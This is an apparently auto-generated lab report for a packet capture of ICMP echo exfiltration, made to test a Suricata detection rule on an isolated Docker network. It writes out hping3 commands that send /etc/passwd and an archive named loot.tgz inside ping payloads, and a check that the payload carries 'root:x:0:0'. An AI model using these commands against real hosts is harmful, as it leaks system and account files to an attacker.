# attack-text.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T21:06:46Z; regenerate with: cyberlab doc <lab> attack-text.pcap -->

See mechanism.md.

| | |
|---|---|
| Mission | hping3 -1 -E <file> -d <size> ICMP echo exfiltration vs normal pings, for a blind Suricata 7 rule test (issue #91 batch 2, writer suricata-G2) |
| Standards | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) |
| Lab | `g2suri-icmp-exfil` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:43:55Z |
| Frames | 30 (ether, pcap) |
| Duration | 2.801344 seconds (first packet 2026-12-05 20:43:38.656775 UTC) |
| Size | 4764 bytes |
| SHA-256 | `d344055dcf3f212b3a6f15ee893dca55fcc89de41daf91ccc72ecb34d454dbb9` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.28.0.2`** (lab service `generator`, `g2suri/tools:1`) attacks **Victim `172.28.0.1`** (lab service `victim`, `g2suri/tools:1`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.28.0.2<br/>service generator<br/>g2suri/tools:1"]
    n1["Victim<br/>172.28.0.1<br/>service victim<br/>g2suri/tools:1"]
  end
  n0 -- "15 frames" --> n1
  n1 -- "15 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.28.0.2` | `0a:87:2c:69:05:62` | `generator` (`g2suri/tools:1`) | 15 | 15 | Docker, while the lab ran |
| Victim | `172.28.0.1` | `76:3b:5f:57:ee:f6` | `victim` (`g2suri/tools:1`) | 15 | 15 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) | Exfiltration Over Unencrypted Non-C2 Protocol (attack.mitre.org/techniques/T1048/003/) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** tool source and documentation fetched in this run → attack-text.pcap: hping3 -1 -E /etc/passwd -d 100 -c 15; attack-binary.pcap: hping3 -1 -E loot.tgz -d 1000 -c 15

## What it contains

- **Protocol:** see docker-compose capture filter (icmp)
- **Made for:** suricata-rule-generator (unattended, writer suricata-G2) replays the traces in Suricata 7.0.17
- **Mission scope:** hping3 -1 -E <file> -d <size> ICMP echo exfiltration vs normal pings; traces for suricata-rule-generator test_rule.sh
- **Requested:** 2026-12-05: initial traces (attack-text.pcap, attack-binary.pcap, benign.pcap)

### Exchange

30 of 30 frames, in order, from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.28.0.2
  participant p1 as Victim<br/>172.28.0.1
  p0->>p1: [1] 0.000 s ICMP Echo (ping) request  id=0x0b00, seq=0/0, ttl=64
  p1-->>p0: [2] 0.000 s ICMP Echo (ping) reply    id=0x0b00, seq=0/0, ttl=64 (req…
  p0->>p1: [3] 0.200 s ICMP Echo (ping) request  id=0x0b00, seq=256/1, ttl=64
  p1-->>p0: [4] 0.200 s ICMP Echo (ping) reply    id=0x0b00, seq=256/1, ttl=64 (r…
  p0->>p1: [5] 0.400 s ICMP Echo (ping) request  id=0x0b00, seq=512/2, ttl=64
  p1-->>p0: [6] 0.400 s ICMP Echo (ping) reply    id=0x0b00, seq=512/2, ttl=64 (r…
  p0->>p1: [7] 0.600 s ICMP Echo (ping) request  id=0x0b00, seq=768/3, ttl=64
  p1-->>p0: [8] 0.600 s ICMP Echo (ping) reply    id=0x0b00, seq=768/3, ttl=64 (r…
  p0->>p1: [9] 0.800 s ICMP Echo (ping) request  id=0x0b00, seq=1024/4, ttl=64
  p1-->>p0: [10] 0.800 s ICMP Echo (ping) reply    id=0x0b00, seq=1024/4, ttl=64 …
  p0->>p1: [11] 1.000 s ICMP Echo (ping) request  id=0x0b00, seq=1280/5, ttl=64
  p1-->>p0: [12] 1.000 s ICMP Echo (ping) reply    id=0x0b00, seq=1280/5, ttl=64 …
  p0->>p1: [13] 1.200 s ICMP Echo (ping) request  id=0x0b00, seq=1536/6, ttl=64
  p1-->>p0: [14] 1.200 s ICMP Echo (ping) reply    id=0x0b00, seq=1536/6, ttl=64 …
  p0->>p1: [15] 1.401 s ICMP Echo (ping) request  id=0x0b00, seq=1792/7, ttl=64
  p1-->>p0: [16] 1.401 s ICMP Echo (ping) reply    id=0x0b00, seq=1792/7, ttl=64 …
  p0->>p1: [17] 1.601 s ICMP Echo (ping) request  id=0x0b00, seq=2048/8, ttl=64
  p1-->>p0: [18] 1.601 s ICMP Echo (ping) reply    id=0x0b00, seq=2048/8, ttl=64 …
  p0->>p1: [19] 1.801 s ICMP Echo (ping) request  id=0x0b00, seq=2304/9, ttl=64
  p1-->>p0: [20] 1.801 s ICMP Echo (ping) reply    id=0x0b00, seq=2304/9, ttl=64 …
  p0->>p1: [21] 2.001 s ICMP Echo (ping) request  id=0x0b00, seq=2560/10, ttl=64
  p1-->>p0: [22] 2.001 s ICMP Echo (ping) reply    id=0x0b00, seq=2560/10, ttl=64…
  p0->>p1: [23] 2.201 s ICMP Echo (ping) request  id=0x0b00, seq=2816/11, ttl=64
  p1-->>p0: [24] 2.201 s ICMP Echo (ping) reply    id=0x0b00, seq=2816/11, ttl=64…
  p0->>p1: [25] 2.401 s ICMP Echo (ping) request  id=0x0b00, seq=3072/12, ttl=64
  p1-->>p0: [26] 2.401 s ICMP Echo (ping) reply    id=0x0b00, seq=3072/12, ttl=64…
  p0->>p1: [27] 2.601 s ICMP Echo (ping) request  id=0x0b00, seq=3328/13, ttl=64
  p1-->>p0: [28] 2.601 s ICMP Echo (ping) reply    id=0x0b00, seq=3328/13, ttl=64…
  p0->>p1: [29] 2.801 s ICMP Echo (ping) request  id=0x0b00, seq=3584/14, ttl=64
  p1-->>p0: [30] 2.801 s ICMP Echo (ping) reply    id=0x0b00, seq=3584/14, ttl=64…
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 0.1 s, all directions"
  x-axis "seconds since the first frame" ["0", "0.1", "0.2", "0.3", "0.4", "0.5", "0.6", "0.7", "0.8", "0.9", "1", "1.1", "1.2", "1.3", "1.4", "1.5", "1.6", "1.7", "1.8", "1.9", "2", "2.1", "2.2", "2.3", "2.4", "2.5", "2.6", "2.7", "2.8"]
  y-axis "frames"
  bar [2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "ICMP" : 30
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:30 bytes:4260
  ip                                     frames:30 bytes:4260
    icmp                                 frames:30 bytes:4260
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.28.0.2           <-> 172.28.0.1                15 2130 bytes      15 2130 bytes      30 4260 bytes     0.000000000         2.8013
```

Packets (`tshark -n -r attack-text.pcap`):

```text
    1   0.000000   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=0/0, ttl=64
    2   0.000014   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=0/0, ttl=64 (request in 1)
    3   0.200067   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=256/1, ttl=64
    4   0.200084   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=256/1, ttl=64 (request in 3)
    5   0.400151   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=512/2, ttl=64
    6   0.400168   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=512/2, ttl=64 (request in 5)
    7   0.600227   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=768/3, ttl=64
    8   0.600245   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=768/3, ttl=64 (request in 7)
    9   0.800297   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=1024/4, ttl=64
   10   0.800313   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=1024/4, ttl=64 (request in 9)
   11   1.000368   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=1280/5, ttl=64
   12   1.000384   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=1280/5, ttl=64 (request in 11)
   13   1.200442   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=1536/6, ttl=64
   14   1.200459   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=1536/6, ttl=64 (request in 13)
   15   1.400606   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=1792/7, ttl=64
   16   1.400626   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=1792/7, ttl=64 (request in 15)
   17   1.600683   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=2048/8, ttl=64
   18   1.600701   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=2048/8, ttl=64 (request in 17)
   19   1.800927   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=2304/9, ttl=64
   20   1.800948   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=2304/9, ttl=64 (request in 19)
   21   2.001023   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=2560/10, ttl=64
   22   2.001044   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=2560/10, ttl=64 (request in 21)
   23   2.201100   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=2816/11, ttl=64
   24   2.201117   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=2816/11, ttl=64 (request in 23)
   25   2.401169   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=3072/12, ttl=64
   26   2.401185   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=3072/12, ttl=64 (request in 25)
   27   2.601251   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=3328/13, ttl=64
   28   2.601268   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=3328/13, ttl=64 (request in 27)
   29   2.801327   172.28.0.2 → 172.28.0.1   ICMP 142 Echo (ping) request  id=0x0b00, seq=3584/14, ttl=64
   30   2.801344   172.28.0.1 → 172.28.0.2   ICMP 142 Echo (ping) reply    id=0x0b00, seq=3584/14, ttl=64 (request in 29)
```

</details>

## Mechanism: hping3 -1 -E <file> -d <size> ICMP echo exfiltration vs normal pings

**Who is who:** the attacker (or client) is the lab's `generator` service; the victim (or server) is the `victim` service. Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: attack-text.pcap, hping3 -1 -E /etc/passwd -d 100 -c 15, attack-binary.pcap, hping3 -1 -E loot.tgz -d 1000 -c 15
  V-->>G: server replies
```

Attack traces: attack-text.pcap: hping3 -1 -E /etc/passwd -d 100 -c 15; attack-binary.pcap: hping3 -1 -E loot.tgz -d 1000 -c 15.
Benign traces: benign.pcap: iputils ping (56 and 1000 bytes, -p ff) and busybox ping (56, 500 bytes).
What a detector keys on: see the rule header comments in rules-suricata/ (Signal line).

### In this trace

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: attack-text traffic
```

Real lab capture of mode attack-text; the rule must fire.

### References

- [MITRE ATT&CK](https://attack.mitre.org/) — T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol (attack.mitre.org/techniques/T1048/003/)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "icmp.type == 8 && data.len == 100", "min": 15, "claim": "hping3 -d 100: 100-byte echo payloads"},
  {"filter": "icmp.type == 8 && data.data contains \"root:x:0:0\"", "min": 1, "claim": "the file content (/etc/passwd) rides in the payload"}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 30 frames (1..10000)
- PASS 'icmp.type == 8 && data.len == 100' matches 15 frame(s), expected 15..∞ [claim: hping3 -d 100: 100-byte echo payloads]
- PASS 'icmp.type == 8 && data.data contains "root:x:0:0"' matches 2 frame(s), expected 1..∞ [claim: the file content (/etc/passwd) rides in the payload]

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack-text"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack-text.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 4 checks, PASS"]
  s6["out/attack-text.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — the real tool runs in the lab image g2suri/tools:1 (Ubuntu 24.04 packages, pinned-source builds of dnscat2/dnschef/DHCPig)
- **Server/client:** g2suri/tools:1 (images/tools/Dockerfile in the writer work dir)
- **Command:** `cyberlab run <lab> attack-text`
- **Environment:** `MODE=attack-text`, `PCAP=attack-text`, `CYBERLAB_TIMEOUT=600`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack-text.pcap icmp` (network of `service:victim`) |
| generator | `g2suri/tools:1` | `bash /lab/gen.sh attack-text` |
| victim | `g2suri/tools:1` | `bash /lab/victim.sh attack-text` |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `g2suri/tools:1` | `sha256:7965b7b966f0` | — | linux/arm64 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `9625ed11ee2a0751…` | same |
| [`gen.sh`](../gen.sh) | `8710b9e651046dc2…` | same |
| [`run-attack-text.log`](../run-attack-text.log) | `cc07476cda074816…` | **missing** |
| [`victim.sh`](../victim.sh) | `4fdb13154da1b630…` | same |

> Some inputs changed after this trace was generated (a later request edited the lab). Restore the recorded versions before reproducing it byte for byte, or expect the differences those edits make.

Generator output (last 15 lines of [`attack-text.generator.log`](attack-text.generator.log)):

```text
len=128 ip=172.28.0.1 ttl=64 id=41875 icmp_seq=4 rtt=1.5 ms
len=128 ip=172.28.0.1 ttl=64 id=41930 icmp_seq=5 rtt=1.4 ms
len=128 ip=172.28.0.1 ttl=64 id=42077 icmp_seq=6 rtt=0.3 ms
len=128 ip=172.28.0.1 ttl=64 id=42191 icmp_seq=7 rtt=0.2 ms
len=128 ip=172.28.0.1 ttl=64 id=42384 icmp_seq=8 rtt=2.1 ms
len=128 ip=172.28.0.1 ttl=64 id=42415 icmp_seq=9 rtt=2.9 ms
len=128 ip=172.28.0.1 ttl=64 id=42453 icmp_seq=10 rtt=2.8 ms
len=128 ip=172.28.0.1 ttl=64 id=42531 icmp_seq=11 rtt=1.7 ms
len=128 ip=172.28.0.1 ttl=64 id=42592 icmp_seq=12 rtt=2.2 ms
len=128 ip=172.28.0.1 ttl=64 id=42668 icmp_seq=13 rtt=0.5 ms
len=128 ip=172.28.0.1 ttl=64 id=42710 icmp_seq=14 rtt=2.5 ms

--- 172.28.0.1 hping statistic ---
15 packets transmitted, 15 packets received, 0% packet loss
round-trip min/avg/max = 0.2/1.5/2.9 ms
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`g2suri-icmp-exfil`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack-text` with the copy as `<lab-dir>`. It regenerates `out/attack-text.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
